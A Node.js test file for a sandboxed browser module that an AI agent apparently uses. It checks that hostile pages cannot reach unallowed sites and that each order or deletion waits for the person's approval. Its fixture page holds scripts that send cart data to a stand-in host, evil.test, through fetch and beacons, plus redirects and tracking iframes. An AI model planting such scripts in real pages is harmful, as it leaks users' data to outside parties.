import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { mkdtempSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { WebBrowsers, siteAllowed, siteOf } from '../src/web-browser.js';

// L199: a web task opens only the sites the person allowed for it, and nothing is sent, posted, bought or paid without the
// person's OK for that one action. A real Chromium against local fake sites only: shop.test is allowed, evil.test and
// cdn.test are not. Their made-up public addresses are checked like any other, then connected to local fake servers.
const temporary = label => mkdtempSync(path.join(os.tmpdir(), `rex-desk-${label}-`));
const serve = handler => new Promise(resolve => { const server = http.createServer(handler); server.listen(0, '127.0.0.1', () => resolve(server)); });
const SHOP = `<title>Shop</title><h1>Cart</h1>
  <a href="http://evil.test/from-link">Partner deals</a>
  <a href="/go">Today's offers</a>
  <a href="/delete?id=7">Delete item</a>
  <a href="/manual.zip">Manual</a>
  <a href="/about">About us</a>
  <form method="post" action="/order"><input name="note" placeholder="Note"><button>Place order</button></form>
  <form id="f2" method="get" action="/search"><input id="s" placeholder="Search" oninput="document.getElementById('f2').submit()"></form>
  <input name="card" placeholder="Card number"><input type="password" name="pw" placeholder="Password">
  <img src="http://cdn.test/pixel.png"><iframe src="http://evil.test/from-frame"></iframe>
  <script>
    fetch('/beacon', { method: 'POST', body: 'cart=7' }).catch(() => {});
    navigator.sendBeacon && navigator.sendBeacon('/beacon2', 'cart=7');
    fetch('http://evil.test/from-fetch?cart=7').catch(() => {});
    try { new WebSocket('ws://shop.test/live'); } catch {}
    window.open('http://shop.test/popup');
  </script>`;

test('sites: only the ones the person allowed (and their own subdomains), never a look-alike', () => {
  assert.equal(siteOf('https://www.Shop.test/a'), 'shop.test');
  assert.ok(siteAllowed(['shop.test'], 'www.shop.test')); assert.ok(siteAllowed(['shop.test'], 'shop.test'));
  assert.ok(!siteAllowed(['shop.test'], 'evilshop.test')); assert.ok(!siteAllowed(['shop.test'], 'shop.test.evil.test')); assert.ok(!siteAllowed(['pay.shop.test'], 'shop.test'));
});

test('hostile pages: other sites, redirects, background sending, popups, downloads, acting links and forms never get out without the person', async () => {
  const shopHits = [], evilHits = [];
  const shop = await serve((request, response) => {
    shopHits.push(`${request.method} ${request.url}`);
    if (request.url === '/go') { response.writeHead(302, { location: 'http://evil.test/from-redirect' }); return response.end(); }
    if (request.url === '/manual.zip') { response.writeHead(200, { 'content-type': 'application/zip', 'content-disposition': 'attachment; filename=manual.zip' }); return response.end('PK'); }
    if (request.url === '/order') return response.end('<title>Ordered</title><p>Order placed</p>');
    response.setHeader('content-type', 'text/html'); response.end(request.url === '/' ? SHOP : `<title>${request.url}</title><p>page ${request.url}</p>`);
  });
  const evil = await serve((request, response) => { evilHits.push(request.url); response.end('evil'); });
  const lookup = async name => ({ 'shop.test': [{ address: '93.184.216.34' }], 'evil.test': [{ address: '93.184.216.35' }], 'cdn.test': [{ address: '93.184.216.35' }] })[name] || [];
  const dial = (ip, port) => ip === '93.184.216.34' ? ['127.0.0.1', shop.address().port] : ip === '93.184.216.35' ? ['127.0.0.1', evil.address().port] : [ip, port];
  const sites = ['shop.test'], asked = [], answers = [];
  const browsers = new WebBrowsers({ directory: temporary('web-ok'), lookup, dial, sitesOf: () => sites,
    askOk: async (runId, request) => { asked.push(request.what); return answers.shift() ?? false; }, askSite: (runId, site, why) => asked.push(`site ${site}`) });
  try {
    // A site the person has not allowed: not opened, the person is asked instead.
    const refused = await browsers.open('t', 'http://evil.test/');
    assert.equal(refused.opened, false); assert.ok(asked.includes('site evil.test'));
    const page = await browsers.open('t', 'http://shop.test/');
    await new Promise(resolve => setTimeout(resolve, 800));
    const seen = await browsers.view('t');
    assert.match(seen.text, /Cart/);
    const listed = [...(page.otherSites || []), ...(seen.otherSites || [])];
    assert.ok(listed.includes('evil.test') && listed.includes('cdn.test'), `the page's other sites are listed, blocked: ${listed}`);
    // Numbers change from one load to the next: always from a fresh read, like the agent does.
    const number = async name => { const now = await browsers.view('t'); const found = now.items.find(item => item.includes(name)); assert.ok(found, `${name} on the page`); return Number(found.match(/^\[(\d+)\]/)[1]); };
    // Plain reading links work without asking.
    assert.match((await browsers.click('t', await number('About us'))).title, /about/);
    await browsers.open('t', 'http://shop.test/');
    // A link to another site, and a redirect to one, never reach it.
    await browsers.click('t', await number('Partner deals'));
    await browsers.open('t', 'http://shop.test/'); await browsers.click('t', await number("Today's offers"));
    // A GET link that does something is asked about; declined, it never happens.
    await browsers.open('t', 'http://shop.test/');
    await assert.rejects(browsers.click('t', await number('Delete item')), /did not OK/);
    // A download is refused.
    await browsers.open('t', 'http://shop.test/'); await browsers.click('t', await number('Manual'));
    // Typing in a field the page sends by itself (script submit) does not move the page; Enter asks first.
    await browsers.open('t', 'http://shop.test/');
    await browsers.type('t', await number('Search'), 'shoes');
    const noteAt = await number('Note'); const before = (await browsers.session('t')).page.url();
    await assert.rejects(browsers.type('t', noteAt, 'leave at door', { submit: true }), error => { assert.match(error.message, /did not OK/, `${error.message} (page ${before}) hits: ${shopHits.slice(-6).join(", ")}`); return true; });
    // Passwords and card numbers are never typed by the agent.
    await assert.rejects(browsers.type('t', await number('Card number'), '4111111111111111'), /only by the person/);
    await assert.rejects(browsers.type('t', await number('Password'), 'secret'), /only by the person/);
    // The person OKs one order: exactly one order goes out.
    await assert.rejects(browsers.click('t', await number('Place order')), /did not OK/);
    answers.push(true);
    const ordered = await browsers.click('t', await number('Place order'));
    assert.match(ordered.text, /Order placed/);
    await new Promise(resolve => setTimeout(resolve, 500));
    assert.deepEqual(evilHits, [], 'nothing reached a site the person did not allow');
    const sends = shopHits.filter(hit => !hit.startsWith('GET'));
    assert.deepEqual(sends, ['POST /order'], 'the only thing sent is the one order the person OK\'d');
    assert.ok(!shopHits.some(hit => hit.startsWith('GET /delete')), 'the acting link never ran');
    assert.ok(!shopHits.some(hit => hit.includes('/search?')), 'the script-sent form never went');
    assert.ok(!shopHits.some(hit => hit.includes('/popup')), 'the popup was closed before it loaded');
    assert.deepEqual(asked.filter(item => item.startsWith('click') || item.startsWith('press')).length, 4, 'every action was asked about, one at a time');
  } finally { await browsers.closeAll(); shop.close(); evil.close(); }
});

test('signed-in web tasks are off: a sign-in a site sets is gone in the next session, and the profile folder is deleted', async () => {
  const { existsSync } = await import('node:fs');
  const { SIGNED_IN_WEB } = await import('../src/web-browser.js');
  assert.equal(SIGNED_IN_WEB, false, 'off until Rex decides');
  const site = await serve((request, response) => {
    response.setHeader('content-type', 'text/html');
    if (request.url === '/login') { response.setHeader('set-cookie', 'session=abc; Max-Age=86400; Path=/'); return response.end('<title>Signed in</title>'); }
    response.end(`<title>${/session=abc/.test(request.headers.cookie || '') ? 'Still signed in' : 'Signed out'}</title>`);
  });
  const directory = temporary('web-signin');
  const make = () => new WebBrowsers({ directory, lookup: async () => [{ address: '93.184.216.34' }], dial: () => ['127.0.0.1', site.address().port], sitesOf: () => ['shop.test'] });
  try {
    const first = make();
    await first.open('t', 'http://shop.test/login');
    assert.match((await first.open('t', 'http://shop.test/')).title, /Still signed in/, 'within one task the site keeps its sign-in');
    const { profile } = await first.session('t');
    await first.closeAll();
    assert.ok(!existsSync(profile), 'the profile is deleted when the browser closes');
    const second = make();
    assert.match((await second.open('t', 'http://shop.test/')).title, /Signed out/, 'a new browser, also for the same task, starts signed out');
    await second.closeAll();
  } finally { site.close(); }
});
